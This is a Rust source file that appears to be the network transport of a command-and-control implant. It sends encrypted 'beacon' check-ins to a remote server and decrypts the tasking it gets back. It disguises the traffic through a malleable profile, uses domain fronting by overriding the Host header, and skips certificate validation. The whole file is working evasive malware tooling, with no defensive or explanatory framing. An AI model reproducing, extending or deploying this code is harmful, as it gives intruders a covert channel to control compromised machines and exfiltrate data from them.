use base64::{engine::general_purpose::STANDARD as B64, Engine};
use shared::crypto::CryptoCtx;
use shared::profile::MalleableProfile;
use shared::protocol::{Beacon, BeaconResponse};

pub struct Transport {
    base_url: String,
    crypto: CryptoCtx,
    client: reqwest::blocking::Client,
    profile: MalleableProfile,
}

impl Transport {
    pub fn new(base_url: &str, psk_hex: &str, user_agent: &str, profile: MalleableProfile) -> Option<Self> {
        let key = CryptoCtx::key_from_hex(psk_hex).ok()?;

        let client = reqwest::blocking::Client::builder()
            .danger_accept_invalid_certs(true)
            .user_agent(user_agent)
            .timeout(std::time::Duration::from_secs(30))
            .tcp_keepalive(std::time::Duration::from_secs(60))
            .build()
            .ok()?;

        Some(Self {
            base_url: base_url.trim_end_matches('/').to_string(),
            crypto: CryptoCtx::new(&key),
            client,
            profile,
        })
    }

    pub fn checkin(&self, beacon: &Beacon) -> Option<BeaconResponse> {
        let json = serde_json::to_vec(beacon).ok()?;
        let encrypted = self.crypto.encrypt(&json).ok()?;

        // Wrap payload so it matches the declared Content-Type
        // NOTE: server listener must unwrap the JSON envelope for json profiles
        let body = if self.profile.content_type.contains("json") {
            format!(r#"{{"d":"{}","v":1}}"#, B64.encode(&encrypted))
        } else {
            B64.encode(&encrypted)
        };

        let url = format!("{}{}", self.base_url, self.profile.beacon_uri);

        let mut request = self.client
            .post(&url)
            .header("Content-Type", &self.profile.content_type)
            .body(body);

        // Apply profile headers (includes domain fronting Host header if set)
        for (k, v) in &self.profile.headers {
            request = request.header(k, v);
        }

        // Domain fronting: override Host header
        if let Some(ref host) = self.profile.host_header {
            request = request.header("Host", host);
        }

        let resp = match request.send() {
            Ok(r) => r,
            Err(_) => return None,
        };

        if !resp.status().is_success() {
            return None;
        }

        let resp_body = resp.bytes().ok()?;
        let encrypted_resp = B64.decode(&resp_body).ok()?;
        let plaintext = self.crypto.decrypt(&encrypted_resp).ok()?;
        serde_json::from_slice(&plaintext).ok()
    }
}
